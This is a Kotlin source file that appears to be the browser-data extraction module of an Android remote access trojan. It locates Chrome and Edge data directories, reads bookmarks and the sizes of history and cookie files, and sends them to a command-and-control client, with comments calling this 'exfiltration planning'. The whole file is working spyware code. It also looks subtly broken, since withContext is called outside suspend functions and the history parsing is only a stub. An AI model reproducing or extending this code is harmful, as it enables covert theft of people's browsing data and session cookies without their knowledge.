package com.cyberneurova.rat.extraction

import android.content.Context
import android.os.Environment
import com.cyberneurova.rat.core.C2Client
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import org.json.JSONArray
import org.json.JSONObject
import java.io.File

object BrowserDataDumper {

    /**
     * Dumps Chrome Browser Data (History, Bookmarks, Cookies).
     * Relies on MANAGE_EXTERNAL_STORAGE permission to access Android/data/chrome.
     */
    fun dumpChromeData(context: Context, c2Client: C2Client) {
        withContext(Dispatchers.IO) {
            try {
                val chromeDir = File(Environment.getExternalStorageDirectory(), "Android/data/com.android.chrome/files")
                
                if (chromeDir.exists()) {
                    val dataReport = JSONObject()
                    
                    // 1. History
                    val historyFile = File(chromeDir, "Default/History")
                    if (historyFile.exists()) {
                        dataReport.put("history_size_kb", historyFile.length() / 1024)
                        // In a full implementation, we'd parse SQLite here.
                        // For now, we report existence and size for exfiltration planning.
                    }

                    // 2. Bookmarks
                    val bookmarksFile = File(chromeDir, "Default/Bookmarks")
                    if (bookmarksFile.exists()) {
                        dataReport.put("bookmarks_exists", true)
                        // Bookmarks is JSON, easier to parse
                        val bookmarksJson = bookmarksFile.readText()
                        dataReport.put("bookmarks_content", bookmarksJson.take(5000)) // Limit size
                    }

                    // 3. Cookies
                    val cookiesFile = File(chromeDir, "Default/Cookies")
                    if (cookiesFile.exists()) {
                        dataReport.put("cookies_size_kb", cookiesFile.length() / 1024)
                    }

                    val payload = JSONObject().apply {
                        put("type", "browser_dump")
                        put("browser", "chrome")
                        put("details", dataReport)
                    }
                    c2Client.sendData(payload)
                } else {
                    c2Client.sendData(JSONObject().put("type", "error").put("msg", "Chrome dir not found"))
                }
            } catch (e: Exception) {
                c2Client.sendData(JSONObject().put("type", "error").put("msg", e.message))
            }
        }
    }

    /**
     * Dumps Microsoft Edge Browser Data.
     */
    fun dumpEdgeData(context: Context, c2Client: C2Client) {
        withContext(Dispatchers.IO) {
            try {
                val edgeDir = File(Environment.getExternalStorageDirectory(), "Android/data/com.microsoft.emmx/files")
                
                if (edgeDir.exists()) {
                    val dataReport = JSONObject()
                    
                    val historyFile = File(edgeDir, "Default/History")
                    if (historyFile.exists()) {
                        dataReport.put("history_size_kb", historyFile.length() / 1024)
                    }

                    val cookiesFile = File(edgeDir, "Default/Cookies")
                    if (cookiesFile.exists()) {
                        dataReport.put("cookies_size_kb", cookiesFile.length() / 1024)
                    }

                    val payload = JSONObject().apply {
                        put("type", "browser_dump")
                        put("browser", "edge")
                        put("details", dataReport)
                    }
                    c2Client.sendData(payload)
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }
}
